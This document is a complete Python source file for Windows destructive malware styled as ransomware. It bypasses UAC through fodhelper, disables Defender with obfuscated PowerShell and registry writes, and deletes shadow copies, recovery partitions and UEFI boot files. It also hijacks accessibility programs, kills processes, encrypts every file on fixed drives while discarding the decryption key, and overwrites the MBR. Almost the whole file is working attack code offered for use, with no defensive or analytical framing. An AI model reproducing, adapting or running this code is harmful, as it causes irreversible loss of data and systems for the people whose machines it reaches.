# ransomware.py - Python 3.8+ / Windows 10/11 / pywin32 + pycryptodome + Pillow
# Self-contained. Wallpaper first → Notepad fake-typing (PID focus) → pre-payload →
# user encrypt → MessageBox OK → Defender again + staged kill → system encrypt → MBR.
# RSA-2048 + AES-256-CBC. Private key discarded. Win11 Notepad + Tamper best-effort.

import os
import sys
import struct
import ctypes
import ctypes.wintypes as wintypes
import string
import subprocess
import winreg
import shutil
import time
import concurrent.futures
import base64
import random
from Crypto.PublicKey import RSA
from Crypto.Cipher import AES, PKCS1_OAEP
from Crypto.Random import get_random_bytes
from Crypto.Util.Padding import pad

try:
    from PIL import Image, ImageDraw, ImageFont
except ImportError:
    Image = ImageDraw = ImageFont = None

# ---------------------------------------------------------------------------
# CONFIG
# ---------------------------------------------------------------------------
RANSOM_NOTE_NAME = "COOKED.txt"
ENCRYPTED_EXT = ".cooked"
RSA_KEY_BITS = 2048
WALLPAPER_DIR = os.path.join(os.environ.get("ProgramData", r"C:\ProgramData"), "Cooked")
WALLPAPER_PATH = os.path.join(WALLPAPER_DIR, "cooked.bmp")
SELF_PATH = os.path.abspath(sys.argv[0]).lower()
MAX_WORKERS = min(32, (os.cpu_count() or 4) * 4)
CHUNK = 1024 * 1024
_PS_XOR = 0x5A

HARD_KEEP = {"csrss.exe", "smss.exe", "wininit.exe", "winlogon.exe"}
SOFT_KEEP = {
    "explorer.exe",
    os.path.basename(sys.executable).lower(),
    "python.exe", "pythonw.exe", "notepad.exe",
}
PROTECTED_NAMES = HARD_KEEP | SOFT_KEEP

SYSTEM_PREFIXES = (
    os.path.normcase(os.environ.get("SystemRoot", r"C:\Windows")) + os.sep,
    os.path.normcase(r"C:\Program Files") + os.sep,
    os.path.normcase(r"C:\Program Files (x86)") + os.sep,
)

NOTE_TEXT = (
    "YOUR SYSTEM IS COOKED\n\n"
    "All files on fixed drives have been encrypted.\n"
    "RSA-2048 wrapped AES-256. Private key was never saved.\n"
    "Recovery disabled. VSS gone. Defender neutered.\n"
    "UEFI/ESP boot chain damaged. MBR replaced on legacy BIOS.\n"
    "Accessibility path launches explorer.\n\n"
    "There is nothing to pay and nothing to recover.\n"
)

# ---------------------------------------------------------------------------
# PRIVILEGE
# ---------------------------------------------------------------------------
def enable_privilege(name: str) -> bool:
    advapi32 = ctypes.windll.advapi32
    kernel32 = ctypes.windll.kernel32
    TOKEN_ADJUST_PRIVILEGES = 0x0020
    TOKEN_QUERY = 0x0008
    SE_PRIVILEGE_ENABLED = 0x00000002

    class LUID(ctypes.Structure):
        _fields_ = [("LowPart", wintypes.DWORD), ("HighPart", wintypes.LONG)]

    class LUID_AND_ATTRIBUTES(ctypes.Structure):
        _fields_ = [("Luid", LUID), ("Attributes", wintypes.DWORD)]

    class TOKEN_PRIVILEGES(ctypes.Structure):
        _fields_ = [("PrivilegeCount", wintypes.DWORD), ("Privileges", LUID_AND_ATTRIBUTES * 1)]

    hToken = wintypes.HANDLE()
    if not advapi32.OpenProcessToken(
        kernel32.GetCurrentProcess(),
        TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY,
        ctypes.byref(hToken),
    ):
        return False
    luid = LUID()
    if not advapi32.LookupPrivilegeValueW(None, name, ctypes.byref(luid)):
        kernel32.CloseHandle(hToken)
        return False
    tp = TOKEN_PRIVILEGES()
    tp.PrivilegeCount = 1
    tp.Privileges[0].Luid = luid
    tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED
    advapi32.AdjustTokenPrivileges(hToken, False, ctypes.byref(tp), 0, None, None)
    kernel32.CloseHandle(hToken)
    return True

def enable_all_needed_privs():
    for p in (
        "SeDebugPrivilege",
        "SeLoadDriverPrivilege",
        "SeTakeOwnershipPrivilege",
        "SeBackupPrivilege",
        "SeRestorePrivilege",
        "SeSystemEnvironmentPrivilege",
    ):
        enable_privilege(p)

# ---------------------------------------------------------------------------
# POWERSHELL
# ---------------------------------------------------------------------------
def run_ps_encoded(script: str, timeout: int = 120):
    enc = base64.b64encode(script.encode("utf-16le")).decode("ascii")
    try:
        subprocess.run(
            [
                "powershell", "-NoProfile", "-NonInteractive",
                "-ExecutionPolicy", "Bypass", "-WindowStyle", "Hidden",
                "-EncodedCommand", enc,
            ],
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
            creationflags=0x08000000,
            timeout=timeout,
        )
    except Exception:
        pass

def run_ps_xor_pipeline(plaintext_cmds):
    parts = []
    for cmd in plaintext_cmds:
        raw = cmd.encode("utf-8")
        xored = ",".join(str(b ^ _PS_XOR) for b in raw)
        parts.append(
            f"$k=0x{_PS_XOR:02X};$b=@({xored});$c=-join($b|%{{[char]($_-bxor$k)}});iex $c"
        )
    run_ps_encoded(";".join(parts))

# ---------------------------------------------------------------------------
# UAC
# ---------------------------------------------------------------------------
def uac_bypass_and_relaunch():
    if ctypes.windll.shell32.IsUserAnAdmin():
        return True
    cmd = f'"{sys.executable}" "{os.path.abspath(sys.argv[0])}" --elevated'
    try:
        key = winreg.CreateKey(
            winreg.HKEY_CURRENT_USER,
            r"Software\Classes\ms-settings\shell\open\command",
        )
        winreg.SetValueEx(key, None, 0, winreg.REG_SZ, cmd)
        winreg.SetValueEx(key, "DelegateExecute", 0, winreg.REG_SZ, "")
        winreg.CloseKey(key)
        subprocess.Popen(
            ["C:\\Windows\\System32\\fodhelper.exe"],
            shell=False,
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
        )
        time.sleep(1.5)
        for sub in (
            r"Software\Classes\ms-settings\shell\open\command",
            r"Software\Classes\ms-settings\shell\open",
            r"Software\Classes\ms-settings\shell",
            r"Software\Classes\ms-settings",
        ):
            try:
                winreg.DeleteKey(winreg.HKEY_CURRENT_USER, sub)
            except Exception:
                pass
        sys.exit(0)
    except Exception:
        ctypes.windll.shell32.ShellExecuteW(
            None, "runas", sys.executable,
            f'"{os.path.abspath(sys.argv[0])}" --elevated', None, 1,
        )
        sys.exit(0)
    return False

# ---------------------------------------------------------------------------
# DEFENDER (best-effort on Win11 Tamper Protection)
# ---------------------------------------------------------------------------
def kill_defender():
    for svc in (
        "WinDefend", "WdNisSvc", "Sense", "SecurityHealthService",
        "wscsvc", "WdFilter", "WdBoot", "WdNisDrv",
    ):
        subprocess.run(
            f"sc stop {svc}", shell=True,
            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
            creationflags=0x08000000,
        )
        subprocess.run(
            f"sc config {svc} start= disabled", shell=True,
            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
            creationflags=0x08000000,
        )

    ps_cmds = [
        "Set-MpPreference -DisableRealtimeMonitoring $true",
        "Set-MpPreference -DisableBehaviorMonitoring $true",
        "Set-MpPreference -DisableBlockAtFirstSeen $true",
        "Set-MpPreference -DisableIOAVProtection $true",
        "Set-MpPreference -DisableScriptScanning $true",
        "Set-MpPreference -EnableControlledFolderAccess Disabled",
        "Set-MpPreference -SubmitSamplesConsent 2",
        "Set-MpPreference -MAPSReporting 0",
        "Set-MpPreference -DisableEmailScanning $true",
        "Set-MpPreference -DisableArchiveScanning $true",
        "Set-MpPreference -DisableIntrusionPreventionSystem $true",
        "Set-MpPreference -EnableNetworkProtection Disabled",
        "Set-MpPreference -HighThreatDefaultAction 6",
        "Set-MpPreference -ModerateThreatDefaultAction 6",
        "Set-MpPreference -LowThreatDefaultAction 6",
        "Set-MpPreference -SevereThreatDefaultAction 6",
        "Add-MpPreference -ExclusionPath 'C:\\'",
        f"Add-MpPreference -ExclusionPath '{os.path.dirname(SELF_PATH)}'",
        f"Add-MpPreference -ExclusionProcess '{os.path.basename(sys.executable)}'",
        f"Add-MpPreference -ExclusionProcess '{os.path.basename(SELF_PATH)}'",
    ]
    run_ps_xor_pipeline(ps_cmds)

    reg_writes = [
        (r"SOFTWARE\Policies\Microsoft\Windows Defender", "DisableAntiSpyware", 1),
        (r"SOFTWARE\Policies\Microsoft\Windows Defender", "DisableAntiVirus", 1),
        (r"SOFTWARE\Policies\Microsoft\Windows Defender\Real-Time Protection", "DisableRealtimeMonitoring", 1),
        (r"SOFTWARE\Policies\Microsoft\Windows Defender\Real-Time Protection", "DisableBehaviorMonitoring", 1),
        (r"SOFTWARE\Policies\Microsoft\Windows Defender\Real-Time Protection", "DisableOnAccessProtection", 1),
        (r"SOFTWARE\Policies\Microsoft\Windows Defender\Real-Time Protection", "DisableIOAVProtection", 1),
        (r"SOFTWARE\Policies\Microsoft\Windows Defender\Spynet", "SpyNetReporting", 0),
        (r"SOFTWARE\Policies\Microsoft\Windows Defender\Spynet", "SubmitSamplesConsent", 2),
        (r"SOFTWARE\Microsoft\Windows Defender\Features", "TamperProtection", 0),
        (r"SOFTWARE\Microsoft\Windows Defender\Real-Time Protection", "DisableRealtimeMonitoring", 1),
        (r"SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer", "SmartScreenEnabled", "Off"),
        (
            r"SOFTWARE\Policies\Microsoft\Windows Defender\Windows Defender Exploit Guard\ASR",
            "ExploitGuard_ASR_Rules",
            0,
        ),
    ]
    for path, name, val in reg_writes:
        try:
            key = winreg.CreateKey(winreg.HKEY_LOCAL_MACHINE, path)
            if isinstance(val, str):
                winreg.SetValueEx(key, name, 0, winreg.REG_SZ, val)
            else:
                winreg.SetValueEx(key, name, 0, winreg.REG_DWORD, val)
            winreg.CloseKey(key)
        except Exception:
            pass

    for flt in ("WdFilter", "WdNisDrv", "WdBoot"):
        subprocess.run(
            f"fltmc unload {flt}", shell=True,
            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
            creationflags=0x08000000,
        )
        time.sleep(0.1)

    for proc in (
        "MsMpEng.exe", "NisSrv.exe", "SecurityHealthService.exe",
        "SecurityHealthSystray.exe", "MSASCuiL.exe", "smartscreen.exe",
    ):
        subprocess.run(
            f"taskkill /f /im {proc}", shell=True,
            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
            creationflags=0x08000000,
        )

# ---------------------------------------------------------------------------
# UEFI / ESP
# ---------------------------------------------------------------------------
def cook_uefi():
    mount = "Y:"
    subprocess.run(
        f"mountvol {mount} /s", shell=True,
        stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
        creationflags=0x08000000,
    )
    time.sleep(0.3)
    for path in (
        f"{mount}\\EFI\\Microsoft\\Boot\\bootmgfw.efi",
        f"{mount}\\EFI\\Microsoft\\Boot\\bootmgr.efi",
        f"{mount}\\EFI\\Microsoft\\Boot\\memtest.efi",
        f"{mount}\\EFI\\Boot\\bootx64.efi",
        f"{mount}\\EFI\\Microsoft\\Boot\\BCD",
    ):
        if not os.path.exists(path):
            continue
        try:
            subprocess.run(
                f'takeown /f "{path}" /a', shell=True,
                stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
                creationflags=0x08000000,
            )
            subprocess.run(
                f'icacls "{path}" /grant Administrators:F', shell=True,
                stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
                creationflags=0x08000000,
            )
            try:
                size = os.path.getsize(path)
                with open(path, "r+b") as f:
                    f.write(os.urandom(min(size, 1024 * 1024)))
                    f.truncate(0)
            except Exception:
                pass
            try:
                os.remove(path)
            except Exception:
                pass
        except Exception:
            pass
    for c in (
        "bcdedit /deletevalue {default} recoverysequence",
        "bcdedit /deletevalue {current} recoverysequence",
        "bcdedit /set {default} bootstatuspolicy ignoreallfailures",
        "bcdedit /set {current} bootstatuspolicy ignoreallfailures",
        "bcdedit /set {bootmgr} timeout 0",
    ):
        subprocess.run(
            c, shell=True,
            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
            creationflags=0x08000000,
        )
    subprocess.run(
        f"mountvol {mount} /d", shell=True,
        stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
        creationflags=0x08000000,
    )

# ---------------------------------------------------------------------------
# PRE-PAYLOAD
# ---------------------------------------------------------------------------
def run_pre_payload():
    kill_defender()
    for c in (
        "reagentc /disable",
        "bcdedit /set {default} recoveryenabled No",
        "bcdedit /set {default} bootstatuspolicy ignoreallfailures",
        r'reg add "HKLM\SYSTEM\CurrentControlSet\Control\CrashControl" /v AutoReboot /t REG_DWORD /d 0 /f',
        "vssadmin delete shadows /all /quiet",
    ):
        subprocess.run(
            c, shell=True,
            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
            creationflags=0x08000000,
        )
    # Prefer PowerShell over deprecated wmic
    run_ps_encoded(
        "Get-CimInstance Win32_ShadowCopy -ErrorAction SilentlyContinue | "
        "ForEach-Object { $_.Delete() }"
    )
    run_ps_encoded("Disable-ComputerRestore -Drive C:\\ -ErrorAction SilentlyContinue")
    run_ps_encoded(
        "Get-Partition | Where-Object { $_.Type -eq 'Recovery' -or "
        "($_.Size -gt 400MB -and $_.Size -lt 1.5GB) } | "
        "ForEach-Object { Remove-Partition -DiskNumber $_.DiskNumber "
        "-PartitionNumber $_.PartitionNumber -Confirm:$false -ErrorAction SilentlyContinue }"
    )
    cook_uefi()

# ---------------------------------------------------------------------------
# WALLPAPER
# ---------------------------------------------------------------------------
def create_and_set_wallpaper():
    os.makedirs(WALLPAPER_DIR, exist_ok=True)
    line1, line2 = "YOU'RE COOKED", "THERE'S NOTHING YOU CAN DO"
    width, height = 1920, 1080
    if Image is not None:
        img = Image.new("RGB", (width, height), (0, 0, 0))
        draw = ImageDraw.Draw(img)
        try:
            font = ImageFont.truetype("arial.ttf", 72)
            font2 = ImageFont.truetype("arial.ttf", 48)
        except Exception:
            font = font2 = ImageFont.load_default()
        bbox1 = draw.textbbox((0, 0), line1, font=font)
        bbox2 = draw.textbbox((0, 0), line2, font=font2)
        x1 = (width - (bbox1[2] - bbox1[0])) // 2
        y1 = height // 2 - 80
        x2 = (width - (bbox2[2] - bbox2[0])) // 2
        y2 = height // 2 + 20
        draw.text((x1, y1), line1, fill=(255, 255, 255), font=font)
        draw.text((x2, y2), line2, fill=(255, 255, 255), font=font2)
        img.save(WALLPAPER_PATH, "BMP")
    else:
        row_size = ((width * 3 + 3) // 4) * 4
        pixel_data = b"\x00" * (row_size * height)
        header = struct.pack(
            "<2sIHHIIiiHHIIiiII",
            b"BM", 14 + 40 + len(pixel_data), 0, 0, 54,
            40, width, -height, 1, 24, 0, len(pixel_data), 0, 0, 0, 0,
        )
        with open(WALLPAPER_PATH, "wb") as f:
            f.write(header)
            f.write(pixel_data)
    ctypes.windll.user32.SystemParametersInfoW(0x0014, 0, WALLPAPER_PATH, 0x01 | 0x02)
    try:
        key = winreg.OpenKey(
            winreg.HKEY_CURRENT_USER, r"Control Panel\Desktop", 0, winreg.KEY_SET_VALUE
        )
        winreg.SetValueEx(key, "Wallpaper", 0, winreg.REG_SZ, WALLPAPER_PATH)
        winreg.SetValueEx(key, "WallpaperStyle", 0, winreg.REG_SZ, "10")
        winreg.SetValueEx(key, "TileWallpaper", 0, winreg.REG_SZ, "0")
        winreg.CloseKey(key)
    except Exception:
        pass

# ---------------------------------------------------------------------------
# NOTEPAD FAKE TYPING — Win11-safe focus by PID
# ---------------------------------------------------------------------------
ULONG_PTR = ctypes.c_size_t
INPUT_KEYBOARD = 1
KEYEVENTF_KEYUP = 0x0002
KEYEVENTF_UNICODE = 0x0004
VK_RETURN = 0x0D

class KEYBDINPUT(ctypes.Structure):
    _fields_ = [
        ("wVk", wintypes.WORD),
        ("wScan", wintypes.WORD),
        ("dwFlags", wintypes.DWORD),
        ("time", wintypes.DWORD),
        ("dwExtraInfo", ULONG_PTR),
    ]

class INPUT(ctypes.Structure):
    class _I(ctypes.Union):
        _fields_ = [("ki", KEYBDINPUT)]
    _anonymous_ = ("i",)
    _fields_ = [("type", wintypes.DWORD), ("i", _I)]

def _send_unicode_char(ch: str):
    inp = INPUT()
    inp.type = INPUT_KEYBOARD
    inp.ki.wVk = 0
    inp.ki.wScan = ord(ch)
    inp.ki.dwFlags = KEYEVENTF_UNICODE
    inp.ki.time = 0
    inp.ki.dwExtraInfo = ULONG_PTR(0)
    ctypes.windll.user32.SendInput(1, ctypes.byref(inp), ctypes.sizeof(INPUT))
    inp.ki.dwFlags = KEYEVENTF_UNICODE | KEYEVENTF_KEYUP
    ctypes.windll.user32.SendInput(1, ctypes.byref(inp), ctypes.sizeof(INPUT))

def _send_return():
    inp = INPUT()
    inp.type = INPUT_KEYBOARD
    inp.ki.wVk = VK_RETURN
    inp.ki.wScan = 0
    inp.ki.dwFlags = 0
    inp.ki.time = 0
    inp.ki.dwExtraInfo = ULONG_PTR(0)
    ctypes.windll.user32.SendInput(1, ctypes.byref(inp), ctypes.sizeof(INPUT))
    inp.ki.dwFlags = KEYEVENTF_KEYUP
    ctypes.windll.user32.SendInput(1, ctypes.byref(inp), ctypes.sizeof(INPUT))

WNDENUMPROC = ctypes.WINFUNCTYPE(wintypes.BOOL, wintypes.HWND, wintypes.LPARAM)

def _hwnd_for_pid(pid: int):
    """Return a top-level HWND owned by pid (works for Win11 Notepad)."""
    result = []

    def _cb(hwnd, _lparam):
        p = wintypes.DWORD()
        ctypes.windll.user32.GetWindowThreadProcessId(hwnd, ctypes.byref(p))
        if p.value == pid and ctypes.windll.user32.IsWindowVisible(hwnd):
            result.append(hwnd)
            return False  # stop enum
        return True

    ctypes.windll.user32.EnumWindows(WNDENUMPROC(_cb), 0)
    return result[0] if result else None

def type_note_in_notepad():
    proc = subprocess.Popen(
        ["notepad.exe"],
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL,
    )
    hwnd = None
    for _ in range(50):
        time.sleep(0.1)
        hwnd = _hwnd_for_pid(proc.pid)
        if hwnd:
            break
    if hwnd:
        ctypes.windll.user32.ShowWindow(hwnd, 9)  # SW_RESTORE
        ctypes.windll.user32.SetForegroundWindow(hwnd)
        time.sleep(0.25)

    for ch in NOTE_TEXT:
        if ch == "\n":
            _send_return()
        else:
            _send_unicode_char(ch)
        if ch in ".!\n":
            time.sleep(random.uniform(0.08, 0.18))
        elif ch == " ":
            time.sleep(random.uniform(0.02, 0.06))
        else:
            time.sleep(random.uniform(0.015, 0.045))

    targets = []
    bitmask = ctypes.windll.kernel32.GetLogicalDrives()
    for i, letter in enumerate(string.ascii_uppercase):
        if bitmask & (1 << i):
            root = f"{letter}:\\"
            if ctypes.windll.kernel32.GetDriveTypeW(root) == 3:
                targets.append(os.path.join(root, RANSOM_NOTE_NAME))
    targets.append(os.path.join(os.path.expanduser("~"), "Desktop", RANSOM_NOTE_NAME))
    for t in targets:
        try:
            with open(t, "w", encoding="utf-8") as f:
                f.write(NOTE_TEXT)
        except Exception:
            pass

# ---------------------------------------------------------------------------
# IFEO
# ---------------------------------------------------------------------------
def hijack_logon_path():
    system32 = os.path.join(os.environ.get("SystemRoot", r"C:\Windows"), "System32")
    explorer = os.path.join(system32, "explorer.exe")
    if not os.path.isfile(explorer):
        return
    for name in ("utilman.exe", "sethc.exe", "osk.exe", "Magnify.exe", "Narrator.exe"):
        try:
            key_path = (
                rf"SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\{name}"
            )
            key = winreg.CreateKey(winreg.HKEY_LOCAL_MACHINE, key_path)
            winreg.SetValueEx(key, "Debugger", 0, winreg.REG_SZ, explorer)
            winreg.CloseKey(key)
        except Exception:
            pass
        t = os.path.join(system32, name)
        if not os.path.exists(t):
            continue
        try:
            subprocess.run(
                f'takeown /f "{t}" /a', shell=True,
                stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
                creationflags=0x08000000,
            )
            subprocess.run(
                f'icacls "{t}" /grant Administrators:F', shell=True,
                stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
                creationflags=0x08000000,
            )
            shutil.copy2(explorer, t)
        except Exception:
            pass

# ---------------------------------------------------------------------------
# MESSAGE GATE
# ---------------------------------------------------------------------------
def show_gone_message():
    text = (
        "your pc will be gone now\n\n"
        "Press OK to continue.\n"
        "NT critical set kept (no bugcheck). explorer + python kept."
    )
    ctypes.windll.user32.MessageBoxW(0, text, "COOKED", 0x00000010)

# ---------------------------------------------------------------------------
# PROCESS KILL
# ---------------------------------------------------------------------------
ProcessBreakOnTermination = 29

def _set_critical(pid, critical=False):
    ntdll = ctypes.windll.ntdll
    kernel32 = ctypes.windll.kernel32
    handle = kernel32.OpenProcess(0x0200 | 0x0400, False, pid)
    if not handle:
        return False
    try:
        val = ctypes.c_ulong(1 if critical else 0)
        return (
            ntdll.NtSetInformationProcess(
                handle, ProcessBreakOnTermination, ctypes.byref(val), ctypes.sizeof(val)
            )
            == 0
        )
    finally:
        kernel32.CloseHandle(handle)

def _iter_processes():
    kernel32 = ctypes.windll.kernel32

    class PROCESSENTRY32(ctypes.Structure):
        _fields_ = [
            ("dwSize", wintypes.DWORD),
            ("cntUsage", wintypes.DWORD),
            ("th32ProcessID", wintypes.DWORD),
            ("th32DefaultHeapID", ctypes.POINTER(ctypes.c_ulong)),
            ("th32ModuleID", wintypes.DWORD),
            ("cntThreads", wintypes.DWORD),
            ("th32ParentProcessID", wintypes.DWORD),
            ("pcPriClassBase", ctypes.c_long),
            ("dwFlags", wintypes.DWORD),
            ("szExeFile", ctypes.c_char * 260),
        ]

    pe = PROCESSENTRY32()
    pe.dwSize = ctypes.sizeof(PROCESSENTRY32)
    snap = kernel32.CreateToolhelp32Snapshot(0x00000002, 0)
    if snap == ctypes.c_void_p(-1).value:
        return
    try:
        if kernel32.Process32First(snap, ctypes.byref(pe)):
            while True:
                yield pe.th32ProcessID, pe.szExeFile.decode(errors="ignore")
                if not kernel32.Process32Next(snap, ctypes.byref(pe)):
                    break
    finally:
        kernel32.CloseHandle(snap)

def uncritical_and_kill_all():
    enable_all_needed_privs()
    self_pid = os.getpid()
    userish = []
    for pid, name in _iter_processes():
        if pid == self_pid:
            continue
        low = name.lower()
        _set_critical(pid, critical=False)
        if low in PROTECTED_NAMES:
            continue
        if low in (
            "services.exe", "lsass.exe", "svchost.exe", "dwm.exe",
            "fontdrvhost.exe", "sihost.exe", "taskhostw.exe", "conhost.exe",
        ):
            continue
        userish.append(pid)
    for pid in userish:
        subprocess.run(
            f"taskkill /f /pid {pid}", shell=True,
            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
            creationflags=0x08000000,
        )
    time.sleep(0.4)
    for im in (
        "MsMpEng.exe", "NisSrv.exe", "SecurityHealthService.exe", "SecurityHealthSystray.exe",
        "SearchIndexer.exe", "OneDrive.exe", "chrome.exe", "msedge.exe", "firefox.exe",
        "outlook.exe", "RuntimeBroker.exe", "ApplicationFrameHost.exe", "smartscreen.exe",
    ):
        if im.lower() in PROTECTED_NAMES:
            continue
        subprocess.run(
            f"taskkill /f /im {im}", shell=True,
            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
            creationflags=0x08000000,
        )
        time.sleep(0.05)
    time.sleep(0.5)

# ---------------------------------------------------------------------------
# ENCRYPTION
# ---------------------------------------------------------------------------
def generate_rsa_public_only():
    key = RSA.generate(RSA_KEY_BITS)
    pub = key.publickey().export_key()
    del key
    return pub

def encrypt_file(path: str, rsa_pub_bytes: bytes) -> bool:
    try:
        ap = os.path.abspath(path).lower()
        if ap == SELF_PATH:
            return False
        if path.lower().endswith(ENCRYPTED_EXT) or path.lower().endswith(RANSOM_NOTE_NAME.lower()):
            return False
        if ap == os.path.abspath(WALLPAPER_PATH).lower():
            return False
        if os.path.basename(ap) == "explorer.exe":
            return False

        size = os.path.getsize(path)
        if size == 0:
            return False

        aes_key = get_random_bytes(32)
        iv = get_random_bytes(16)
        cipher_aes = AES.new(aes_key, AES.MODE_CBC, iv)
        enc_aes_key = PKCS1_OAEP.new(RSA.import_key(rsa_pub_bytes)).encrypt(aes_key)

        out_path = path + ENCRYPTED_EXT
        with open(path, "rb") as fin, open(out_path, "wb") as fout:
            fout.write(struct.pack("<I", len(enc_aes_key)))
            fout.write(enc_aes_key)
            fout.write(iv)
            while True:
                chunk = fin.read(CHUNK)
                if not chunk:
                    break
                if len(chunk) % 16 != 0:
                    chunk = pad(chunk, 16)
                fout.write(cipher_aes.encrypt(chunk))
            if size % 16 == 0:
                fout.write(cipher_aes.encrypt(pad(b"", 16)))

        try:
            os.remove(path)
        except Exception:
            pass
        return True
    except Exception:
        return False

def _is_system_path(path: str) -> bool:
    n = os.path.normcase(os.path.abspath(path))
    return any(n.startswith(os.path.normcase(p)) for p in SYSTEM_PREFIXES)

def _collect_files(roots):
    files = []
    for root in roots:
        if not os.path.isdir(root):
            continue
        for dirpath, _, filenames in os.walk(root):
            for name in filenames:
                files.append(os.path.join(dirpath, name))
    return files

def walk_and_encrypt(rsa_pub):
    user_roots, desktop_roots = [], []
    users_dir = os.path.join(os.environ.get("SystemDrive", "C:"), "Users")
    if os.path.isdir(users_dir):
        for name in os.listdir(users_dir):
            if name.lower() in ("public", "default", "default user", "all users"):
                continue
            profile = os.path.join(users_dir, name)
            if os.path.isdir(profile):
                user_roots.append(profile)
                desk = os.path.join(profile, "Desktop")
                if os.path.isdir(desk):
                    desktop_roots.append(desk)

    phase1 = _collect_files(desktop_roots)
    for r in user_roots:
        phase1.extend(_collect_files([r]))
    seen = set()
    phase1_unique = []
    for f in phase1:
        if f not in seen and not _is_system_path(f):
            seen.add(f)
            phase1_unique.append(f)

    with concurrent.futures.ThreadPoolExecutor(max_workers=MAX_WORKERS) as ex:
        list(ex.map(lambda p: encrypt_file(p, rsa_pub), phase1_unique))

    show_gone_message()
    kill_defender()
    uncritical_and_kill_all()

    drives = []
    bitmask = ctypes.windll.kernel32.GetLogicalDrives()
    for i, letter in enumerate(string.ascii_uppercase):
        if bitmask & (1 << i):
            root = f"{letter}:\\"
            if ctypes.windll.kernel32.GetDriveTypeW(root) == 3:
                drives.append(root)

    phase2 = []
    for root in drives:
        for dirpath, _, filenames in os.walk(root):
            for name in filenames:
                full = os.path.join(dirpath, name)
                if full not in seen:
                    phase2.append(full)

    with concurrent.futures.ThreadPoolExecutor(max_workers=MAX_WORKERS) as ex:
        list(ex.map(lambda p: encrypt_file(p, rsa_pub), phase2))

# ---------------------------------------------------------------------------
# MBR (legacy BIOS only; harmless write on UEFI)
# ---------------------------------------------------------------------------
def build_mbr_payload(message: str = "your system is cooked") -> bytes:
    msg = message.encode("ascii")[:60]
    msg_len = len(msg)
    code = bytearray(512)
    code[0:6] = b"\xFA\x31\xC0\x8E\xD8\x8E\xC0"
    code[6:11] = b"\xB8\x03\x00\xCD\x10"
    code[11:14] = b"\xBE\x40\x7C"
    code[14:16] = b"\xB4\x0E"
    code[16:25] = b"\xAC\x08\xC0\x74\x04\xCD\x10\xEB\xF7"
    code[25:28] = b"\xF4\xEB\xFD"
    code[0x40:0x40 + msg_len] = msg
    code[0x40 + msg_len] = 0x00
    code[510] = 0x55
    code[511] = 0xAA
    return bytes(code)

def overwrite_mbr():
    payload = build_mbr_payload("your system is cooked")
    try:
        with open(r"\\.\PhysicalDrive0", "r+b") as disk:
            disk.seek(0)
            disk.write(payload)
            disk.flush()
            os.fsync(disk.fileno())
        return True
    except Exception:
        return False

# ---------------------------------------------------------------------------
# ENTRY
# ---------------------------------------------------------------------------
def main():
    elevated = "--elevated" in sys.argv
    if not elevated and not ctypes.windll.shell32.IsUserAnAdmin():
        uac_bypass_and_relaunch()
        return

    enable_all_needed_privs()

    # 1) Wallpaper first
    create_and_set_wallpaper()

    # 2) Notepad realtime fake typing (PID-based focus for Win11)
    type_note_in_notepad()

    # 3) Defender / recovery / VSS / UEFI
    run_pre_payload()
    hijack_logon_path()

    # 4) Encrypt
    pub = generate_rsa_public_only()
    walk_and_encrypt(pub)

    # 5) MBR last
    overwrite_mbr()

if __name__ == "__main__":
    main()
